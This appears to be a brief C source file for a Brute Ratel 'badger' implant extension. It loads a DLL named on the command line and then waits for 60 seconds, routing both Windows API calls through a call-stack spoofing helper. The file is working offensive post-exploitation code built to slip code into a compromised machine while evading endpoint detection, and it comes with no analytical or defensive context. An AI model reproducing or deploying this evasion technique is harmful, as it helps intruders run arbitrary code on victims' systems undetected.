#include <windows.h>
#include <stdio.h>
#include "badger_exports.h"

WINADVAPI HMODULE WINAPI Kernel32$LoadLibraryA(LPSTR lpBuffer);
WINADVAPI DWORD WINAPI Kernel32$WaitForSingleObject(HANDLE hHandle, DWORD dwMilliseconds);

void coffee(char** argv, int argc, WCHAR** dispatch) {
    if (argc > 0) {
        HMODULE hModule = (HMODULE) BadgerSpoofStackFrame((UINT_PTR) Kernel32$LoadLibraryA, (UINT_PTR)1, (UINT_PTR)argv[0]);
        BadgerSpoofStackFrame((UINT_PTR) Kernel32$WaitForSingleObject, 2, (UINT_PTR)-1, (UINT_PTR)(60* 1000));
    }
}